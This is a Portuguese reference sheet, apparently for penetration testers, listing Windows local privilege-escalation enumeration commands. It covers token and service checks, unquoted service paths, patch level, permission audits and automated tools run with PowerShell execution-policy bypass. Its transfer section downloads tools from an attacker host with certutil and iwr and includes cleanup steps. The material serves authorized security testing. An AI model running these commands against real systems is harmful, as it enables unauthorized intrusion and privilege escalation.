# Enumeração para elevação local em Windows: comandos

Serve aos passos 2, 5 e 6 do `SKILL.md`.

## Token

```cmd
whoami /priv
whoami /groups
whoami /all
```

Em `whoami /groups`, a linha `Mandatory Label\... Mandatory Level` é o nível de integridade (`Medium`, `High`, `System`).

## Manual, com nativos

`wmic` foi descontinuado e não vem instalado por padrão nas builds recentes do Windows 11 e do Server 2025. Use a forma CIM; a forma `wmic` fica para sistemas antigos sem PowerShell 3 ou superior.

```cmd
systeminfo
hostname & echo %USERNAME% & echo %PROCESSOR_ARCHITECTURE%
net user & net localgroup administrators
sc query type= service state= all
schtasks /query /fo LIST /v
cmdkey /list
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

Serviços com conta, modo de início e caminho:

```powershell
Get-CimInstance Win32_Service | Select-Object Name, StartMode, State, StartName, PathName
```

```cmd
:: sistemas antigos:
wmic service get name,startname,startmode,pathname
```

Serviços de início automático com caminho sem aspas e com espaço, fora de `C:\Windows`:

```powershell
Get-CimInstance Win32_Service |
  Where-Object { $_.StartMode -eq 'Auto' -and $_.PathName -notmatch '^\s*"' -and $_.PathName -match '^[^"]+ [^"]*\.exe' -and $_.PathName -notmatch '^C:\\Windows\\' } |
  Select-Object Name, StartName, PathName
```

```cmd
:: sistemas antigos:
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```

Patches instalados:

```powershell
Get-HotFix | Sort-Object InstalledOn | Select-Object HotFixID, InstalledOn
Get-CimInstance Win32_QuickFixEngineering | Select-Object HotFixID, InstalledOn
```

```cmd
:: sistemas antigos:
wmic qfe get HotFixID,InstalledOn
```

`Get-HotFix` não lista atualizações cumulativas instaladas por alguns canais; a build completa em `systeminfo` ou `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v UBR` é a fonte mais confiável do nível de patch.

## Conferir permissão sem enviar nada

```cmd
icacls "C:\caminho\do\arquivo_ou_pasta"
sc qc <servico>
sc sdshow <servico>
```

Em `icacls`, procure `(F)`, `(M)` ou `(W)` para `Users`, `Authenticated Users`, `Everyone` ou a sua conta. Em `sc sdshow`, o direito de reconfigurar é `DC` numa ACE que alcança você (`AU`, `BU`, `WD` ou o seu SID); `RP` e `WP` são iniciar e parar.

Com AccessChk (binário enviado; `-accepteula` evita a janela de licença e grava uma chave em HKCU, que entra na tabela de alterações):

```cmd
accesschk.exe -accepteula -uwcqv "%USERNAME%" *
accesschk.exe -accepteula -uwdq "C:\Program Files"
accesschk.exe -accepteula -quvw "C:\caminho\servico.exe"
```

## Automatizada

```cmd
winPEASx64.exe quiet
powershell -ep bypass -c ". .\PowerUp.ps1; Invoke-AllChecks"
SharpUp.exe audit
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
```

Uma ferramenta basta para a passada ampla; rodar as quatro multiplica o ruído sem acrescentar candidato. Os argumentos do winPEAS mudam entre versões: confira a ajuda da build que você tem.

## Transferência e remoção

Sirva da máquina de ataque, pela interface que fala com o alvo; o host não precisa de saída para a internet.

```bash
python3 -m http.server 8000 --bind <ip_da_interface_do_alvo>
impacket-smbserver pt-<id> . -smb2support -username pt -password '<senha_do_share>'
```

```cmd
mkdir C:\Users\Public\pt-<id>
certutil -urlcache -split -f http://<atacante>:8000/<ferramenta>.exe C:\Users\Public\pt-<id>\<ferramenta>.exe
powershell -c "iwr http://<atacante>:8000/<ferramenta>.exe -OutFile C:\Users\Public\pt-<id>\<ferramenta>.exe"
:: remoção:
rmdir /s /q C:\Users\Public\pt-<id>
certutil -urlcache -split -f http://<atacante>:8000/<ferramenta>.exe delete
```

- `certutil -urlcache` deixa uma cópia no cache do usuário; o `delete` acima a remove.
- Share SMB com usuário e senha: Windows recente recusa acesso de convidado. Sem autenticação, o share fica aberto a qualquer host do segmento enquanto durar.
- Use uma pasta só sua; ferramenta solta em `C:\Windows\Temp` pode ser executada ou trocada por outro usuário.
- Encerre os servidores na máquina de ataque ao terminar.
